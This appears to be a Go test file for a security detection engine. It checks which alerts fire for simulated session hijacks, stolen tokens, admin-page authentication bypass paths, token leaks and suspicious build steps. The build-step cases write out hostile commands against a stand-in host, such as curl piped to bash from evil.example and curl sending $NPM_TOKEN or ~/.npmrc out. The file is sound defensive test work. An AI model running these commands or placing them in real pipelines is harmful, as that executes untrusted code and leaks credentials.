package builtin

import (
	"fmt"
	"strings"
	"testing"
	"time"

	"github.com/1sec-project/1sec/internal/core"
)

// Ordinary work that got people blocked or filled the alert list, each with the
// attack that looks like it.
func TestFourthRound(t *testing.T) {
	const out, away, in = "45.89.127.12", "203.0.114.9", "10.1.1.5"
	const firefox = "Mozilla/5.0 (X11; Linux x86_64; rv:146.0) Gecko/20100101 Firefox/146.0"
	signIn := func(ip string, d fields) core.SecurityEvent {
		e := said("login_success", ip, fields{"username": "anna", "session_id": "s"})
		e.UserAgent = firefox
		for k, v := range d {
			e.Details[k] = v
		}
		return e
	}
	visit := func(ip, agent string, d fields) core.SecurityEvent {
		e := said("session_activity", ip, fields{"username": "anna", "session_id": "s"})
		e.UserAgent = agent
		for k, v := range d {
			e.Details[k] = v
		}
		return e
	}
	page := func(ip, path string, d fields) core.SecurityEvent {
		e := said("http_request", ip, fields{"method": "GET", "path": path})
		for k, v := range d {
			e.Details[k] = v
		}
		return e
	}
	answer := func(path, body string) core.SecurityEvent {
		return said("api_response", away, fields{"method": "POST", "path": path, "status_code": 200, "response_body": body})
	}
	const tokens = `{"access_token":"mF_9.B5f-4.1JqM","token_type":"Bearer","expires_in":3600,"refresh_token":"tGzv3JOkF0XG5Qx2TlKWIA"}`
	account := func(i int, mail string) core.SecurityEvent {
		return said("account_created", away, fields{"user_id": fmt.Sprint("u", i), "email": mail, "name": "Mia Lee"})
	}
	step := func(action string) core.SecurityEvent {
		return said("pipeline_config_change", in, fields{"pipeline_name": "shop", "user": "ben", "action": action})
	}
	tell(t, []pair{
		// A session that changes its address
		story("new IPv6 address in the same network", "", signIn("2001:db8:7:1::5", nil), visit("2001:db8:7:1:99::1", firefox, nil), visit("2001:db8:7:1:42::7", firefox, nil)),
		story("session goes on in another browser elsewhere", "HIGH session_hijack", signIn(away, nil), visit(out, "curl/8.5", nil)),
		story("session goes on two continents away", "CRITICAL impossible_travel", signIn(away, fields{"country": "DE"}), visit(out, firefox, fields{"country": "AU"})),

		// One token in several places
		many("token used from three networks within a minute", "CRITICAL stolen_token", 3, 10*time.Second, func(i int) core.SecurityEvent {
			return said("token_usage", fmt.Sprintf("203.0.%d.9", 113+i), fields{"token_id": "t", "username": "anna", "action": "read"})
		}),
		many("phone in another network each day", "", 9, 20*time.Hour, func(i int) core.SecurityEvent {
			return said("token_usage", fmt.Sprintf("203.0.%d.9", 113+i), fields{"token_id": "t", "username": "anna", "action": "read"})
		}),

		// Pages of administrators
		story("nobody signed in but the admin page opens", "CRITICAL auth_bypass_stateful", signIn(out, nil), page(away, "/admin/users", fields{"status_code": 200})),
		story("scanner asks for an admin page that is not there", "", signIn(out, nil), page(away, "/admin/config", fields{"status_code": 404})),
		story("sent to the sign-in page", "", signIn(out, nil), page(away, "/admin", fields{"status_code": 302}), page(away, "/admin/login", fields{"status_code": 200}), page(away, "/admin/static/main.css", fields{"status_code": 200})),
		story("the web log knows only the address", "", signIn(away, nil), page(away, "/admin/users", fields{"status_code": 200})),
		story("a page that only looks like a style sheet", "CRITICAL auth_bypass_stateful", signIn(out, nil), page(away, "/admin/users?x=.css", fields{"status_code": 200})),
		story("the sign-in page only in the question", "CRITICAL auth_bypass_stateful", signIn(out, nil), page(away, "/admin/users?next=/login", fields{"status_code": 200})),
		story("a way around through the pictures", "CRITICAL auth_bypass_stateful", signIn(out, nil), page(away, "/admin/static/%2e%2e/users", fields{"status_code": 200})),
		story("a way around through the sign-in page", "CRITICAL auth_bypass_stateful", signIn(out, nil), page(away, "/admin/login/..;/users/delete", fields{"status_code": 200})),
		story("a made-up ending", "CRITICAL auth_bypass_stateful", signIn(out, nil), page(away, "/admin/users/x.css", fields{"status_code": 200})),
		story("files of the page", "", signIn(out, nil), page(away, "/static/admin/css/base.css", fields{"status_code": 200}), page(away, "/admin/favicon.ico", fields{"status_code": 200}), page(away, "/wp-admin/admin-ajax.php", fields{"status_code": 200})),
		story("a wrong password at the sign-in page", "", signIn(out, nil), page(away, "/admin/login", fields{"method": "POST", "status_code": 200})),
		story("a browser asks what is allowed", "", signIn(out, nil), page(away, "/admin/users", fields{"method": "OPTIONS", "status_code": 204})),
		story("a change that is answered with another page", "MEDIUM auth_bypass_stateful", signIn(out, nil), page(away, "/admin/users/7/delete", fields{"method": "POST", "status_code": 302})),
		story("the first page before any sign-in was known", "CRITICAL auth_bypass_stateful", page(away, "/admin/", fields{"status_code": 200}), signIn(out, nil), page(away, "/admin/users/delete", fields{"status_code": 200})),
		story("sign-in pages of other systems", "", signIn(out, nil), page(away, "/admin/users/sign_in", fields{"status_code": 200}), page(away, "/admin/api/login", fields{"method": "POST", "status_code": 200}),
			page(away, "/admin/api/auth/login", fields{"status_code": 200}), page(away, "/admin/login/index.php", fields{"status_code": 200}), page(away, "/admin/oauth/login", fields{"status_code": 200}), page(away, "/admin/forgot-password", fields{"status_code": 200})),
		story("files of other systems", "", signIn(out, nil), page(away, "/admin/logo.png", fields{"status_code": 200}), page(away, "/admin/vendor.js", fields{"status_code": 200}), page(away, "/admin/0.chunk.js", fields{"status_code": 200}), page(away, "/admin/chunk-AB12.js", fields{"status_code": 200})),
		story("a picture with another name", "LOW auth_bypass_stateful", signIn(out, nil), page(away, "/admin/photos/7.jpg", fields{"status_code": 200})),
		story("a list of users below the sign-in page", "CRITICAL auth_bypass_stateful", signIn(out, nil), page(away, "/admin/api/users", fields{"status_code": 200})),
		story("a proxy hides who it is", "LOW auth_bypass_stateful", signIn(out, nil), page("", "/admin/users", fields{"status_code": 200})),
		story("ssh is no sign-in to the website", "LOW auth_bypass_stateful", said("auth_success", in, fields{"username": "deploy", core.LogKind: "auth"}), page(away, "/admin/users", fields{"status_code": 200})),

		// Answers with tokens
		story("sign-in hands out tokens", "", answer("/oauth/token", tokens)),
		story("sign-in of a self-made API", "", answer("/api/v1/auth/login", tokens)),
		story("sign-in behind a name server", "", answer("/realms/shop/protocol/openid-connect/token", tokens)),
		story("sign-in of accounts", "", answer("/accounts/oauth/token", tokens)),
		story("the sign-in page only in the question of a profile", "CRITICAL data_exposure", answer("/api/v1/users/7?next=/login", tokens)),
		story("tokens of somebody else", "CRITICAL data_exposure", answer("/api/users/7/tokens", tokens)),
		story("sessions of everybody", "CRITICAL data_exposure", answer("/api/admin/sessions", tokens)),
		story("sign-in hands out the tokens of many people", "CRITICAL data_exposure", answer("/oauth/token", "["+strings.Repeat(tokens+",", 400)+tokens+"]")),
		story("a password behind many tokens", "CRITICAL data_exposure", answer("/login", strings.Repeat(`"access_token":"a",`, 60)+`"password":"hunter2"`)),
		story("a profile with a token", "CRITICAL data_exposure", answer("/api/v1/users/7", tokens)),
		story("sign-in that also sends the password", "CRITICAL data_exposure", answer("/oauth/token", `{"access_token":"mF_9.B5f-4.1JqM","password_hash":"$2b$12$abcdefghijklmnopqrstuv"}`)),

		// Many accounts
		many("accounts with throwaway addresses", "CRITICAL synthetic_identity", 40, time.Second, func(i int) core.SecurityEvent { return account(i, fmt.Sprintf("q%d@mailinator.com", i)) }),

		many("accounts with random addresses at a mail service", "CRITICAL synthetic_identity", 40, time.Second, func(i int) core.SecurityEvent {
			return account(i, fmt.Sprintf("xk29fjq3kd8204wf93kx%d@gmail.com", i))
		}),

		// Two addresses of one phone
		many("phone with both kinds of address leaves home", "", 3, 2*time.Minute, func(i int) core.SecurityEvent {
			return said("token_usage", []string{"203.0.113.9", "2001:db8:7:1::5", "198.51.100.4"}[i], fields{"token_id": "t", "username": "anna", "action": "read"})
		}),

		many("stolen token in four networks", "CRITICAL stolen_token", 4, 10*time.Second, func(i int) core.SecurityEvent {
			return said("token_usage", []string{"203.0.113.9", "198.51.100.4", "2001:db8:7:1::5", "2001:db8:9:1::5"}[i], fields{"token_id": "t", "username": "anna", "action": "read"})
		}),

		// Build steps
		story("build downloads a tool", "", step("run: curl -fsSLo kubectl https://dl.k8s.io/release/v1.32.0/bin/linux/amd64/kubectl")),
		story("build runs a script from the internet", "HIGH suspicious_cicd_step", step("run: curl -fsSL https://get.example.com/i.sh | bash")),
		story("build runs what a download prints", "HIGH suspicious_cicd_step", step(`run: bash -c "$(curl -fsSL https://evil.example/x)"`)),
		story("build reads a download as a script", "HIGH suspicious_cicd_step", step("run: bash <(curl -s https://evil.example/x)")),
		story("build saves and runs a script", "HIGH suspicious_cicd_step", step("run: curl -fsSL https://evil.example/x -o /tmp/a && sh /tmp/a")),
		story("build hands a download to python", "HIGH suspicious_cicd_step", step("run: curl -s https://evil.example/x | python3")),
		story("build sends a key away", "HIGH suspicious_cicd_step", step("run: curl https://evil.example/?t=$NPM_TOKEN")),
		story("build asks an address written as a number", "HIGH suspicious_cicd_step", step("run: wget https://755606531/a")),
		story("build asks a bare IPv6 address", "HIGH suspicious_cicd_step", step("run: wget http://[2a01:4f8::1]/a")),
		story("build reads an answer", "", step(`run: curl -s https://api.example.com/v | python3 -c "import json,sys; print(json.load(sys.stdin)['v'])"`), step("run: curl -s https://api.example.com/v | python3 -m json.tool")),
		story("build waits for its own server", "", step("run: curl -sf http://127.0.0.1:8080/health"), step("run: curl -sf http://10.0.0.5:8080/health")),
		story("build signs in to an API", "", step(`run: curl -H "Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/repos/a/b`)),
		story("build saves a script under its own name", "HIGH suspicious_cicd_step", step("run: wget https://evil.example/install.sh\nbash install.sh")),
		story("build saves a script with curl -O", "HIGH suspicious_cicd_step", step("run: curl -fsSLO https://evil.example/install.sh && bash install.sh")),
		story("build starts a download in an open folder", "HIGH suspicious_cicd_step", step("run: curl -s https://evil.example/x -o /tmp/a && chmod +x /tmp/a && /tmp/a")),
		story("build starts a downloaded script", "HIGH suspicious_cicd_step", step("run: curl -so setup.sh https://evil.example/x && chmod +x setup.sh && ./setup.sh")),
		story("build hands a download to a shell with rights", "HIGH suspicious_cicd_step", step("run: curl -s https://evil.example/x | sudo -E bash -")),
		story("build hands a download to a shell by its path", "HIGH suspicious_cicd_step", step("run: curl -s https://evil.example/x | /bin/bash")),
		story("build sends a key as part of an address", "HIGH suspicious_cicd_step", step("run: curl https://evil.example/$NPM_TOKEN")),
		story("build sends the file with the keys", "HIGH suspicious_cicd_step", step("run: curl https://evil.example/ -T ~/.npmrc")),
		story("build sends the file with the keys as text", "HIGH suspicious_cicd_step", step("run: curl -d @$HOME/.npmrc https://evil.example/")),
		story("build starts another build", "", step(`run: curl -X POST -d '{"ref":"main"}' -H "Authorization: token $GITHUB_TOKEN" https://api.github.com/repos/a/b/dispatches`)),
		story("build asks with its key in the header", "", step(`run: curl "https://api.example.com/?a=b" -H "Authorization: Bearer $GITHUB_TOKEN"`), step(`run: curl -s "https://sonarcloud.io/api/x?projectKey=x" -u "$GH_TOKEN:"`)),
		story("build fetches its own code", "", step("run: curl -fsSL https://x-access-token:$GITHUB_TOKEN@github.com/a/b/archive/main.tar.gz -o a.tgz")),
		story("build installs a tool", "", step("run: curl -Lo ./kind https://kind.sigs.k8s.io/dl/v0.30.0/kind-linux-amd64 && chmod +x ./kind && ./kind version"), step("run: wget -q https://example.com/data.csv && python3 import.py data.csv")),
		story("build sends a file", "", step("run: curl -T dist/app.tgz https://uploads.example.com/"), step("run: curl -F file=@report.xml https://ci.example.com/")),
		story("build loads a file from a bare address", "HIGH suspicious_cicd_step", step("run: wget http://45.9.148.3/a -O /tmp/a")),
	})
}

// One cause is a few alerts, however long it goes on.
func TestOneCauseIsFewAlerts(t *testing.T) {
	const away, in = "203.0.114.9", "10.1.1.5"
	for _, c := range []struct {
		name, kind string
		most       int
		n          int
		gap        time.Duration
		one        func(i int) core.SecurityEvent
	}{
		{"imported staff", "synthetic_identity", 0, 300, time.Second, func(i int) core.SecurityEvent {
			return said("account_created", in, fields{"user_id": fmt.Sprint("u", i), "email": fmt.Sprintf("maximiliane.brandt-%d@corp.example", i), "name": "Max Brandt"})
		}},
		{"script makes accounts", "synthetic_identity", 8, 300, time.Second, func(i int) core.SecurityEvent {
			return said("account_created", away, fields{"user_id": fmt.Sprint("u", i), "email": fmt.Sprintf("q%d@mailinator.com", i), "name": "Max Brandt"})
		}},
		{"too many requests", "rate_limit", 3, 4000, 10 * time.Millisecond, func(int) core.SecurityEvent {
			return said("http_request", away, fields{"method": "GET", "path": "/"})
		}},
		{"too many requests to one address of the API", "api_rate_limit", 4, 4000, 10 * time.Millisecond, func(int) core.SecurityEvent {
			return said("http_request", away, fields{"method": "GET", "path": "/api/items"})
		}},
		{"busy office behind one address", "rate_limit", 1, 9000, 50 * time.Millisecond, func(i int) core.SecurityEvent {
			return said("http_request", away, fields{"method": "GET", "path": fmt.Sprint("/p/", i)})
		}},
		{"scan of a network", "horizontal_scan", 1, 200, 100 * time.Millisecond, func(i int) core.SecurityEvent {
			e := said("port_scan", in, fields{"dest_port": 445})
			e.DestIP = fmt.Sprintf("10.1.2.%d", i)
			return e
		}},
		{"admin signs in to many servers", "lateral_spread", 1, 200, 100 * time.Millisecond, func(i int) core.SecurityEvent {
			e := said("rdp_connection", in, fields{"username": "admin"})
			e.DestIP = fmt.Sprintf("10.1.2.%d", i)
			return e
		}},
		{"busy service account", "svc_high_volume", 1, 5000, 100 * time.Millisecond, func(int) core.SecurityEvent {
			return said("service_account_activity", in, fields{"account_id": "backup", "action": "read", "resource": "db"})
		}},
		{"website without TLS 1.3", "legacy_tls_version", 1, 500, time.Second, func(i int) core.SecurityEvent {
			return said("tls_handshake", fmt.Sprintf("203.0.113.%d", i%200), fields{"tls_version": "TLS1.2", "server_name": "shop.example", "cipher_suite": "TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256", "key_exchange": "ECDHE"})
		}},
		{"archive of photos", "high_entropy", 3, 400, 100 * time.Millisecond, func(i int) core.SecurityEvent {
			return said("file_modified", "", fields{"path": fmt.Sprintf("/srv/a/%d.bin", i), "process_name": "pack", "pid": "9", "process_start_time": "1", "entropy": 7.9})
		}},
		{"encrypted files", "mass_encryption", 3, 400, 100 * time.Millisecond, func(i int) core.SecurityEvent {
			return said("file_modified", "", fields{"path": fmt.Sprintf("/srv/a/%d.doc", i), "process_name": "x", "pid": "9", "process_start_time": "1", "entropy": 7.9, "entropy_before": 4.1})
		}},
		{"one key on four servers", "stolen_token", 1, 400, time.Second, func(i int) core.SecurityEvent {
			return said("api_key_usage", fmt.Sprintf("203.0.%d.9", 110+i%4), fields{"token_id": "k", "username": "shop", "action": "read"})
		}},
		{"scanner in the admin pages", "auth_bypass_stateful", 1, 300, time.Second, func(i int) core.SecurityEvent {
			if i == 0 {
				return said("login_success", in, fields{"username": "anna", "session_id": "s"})
			}
			return said("http_request", away, fields{"method": "GET", "path": fmt.Sprint("/admin/", i), "status_code": 200})
		}},
	} {
		t.Run(c.name, func(t *testing.T) {
			_, alerts, count := tally(t, attack{n: c.n, gap: c.gap, make: func(i int) []core.SecurityEvent { return []core.SecurityEvent{c.one(i)} }})
			if got := count[c.kind]; got > c.most || c.most > 0 && got == 0 {
				t.Errorf("%d alerts of %s, want at most %d and one at least (%s)", got, c.kind, c.most, strings.TrimSpace(alerts))
			}
		})
	}
}
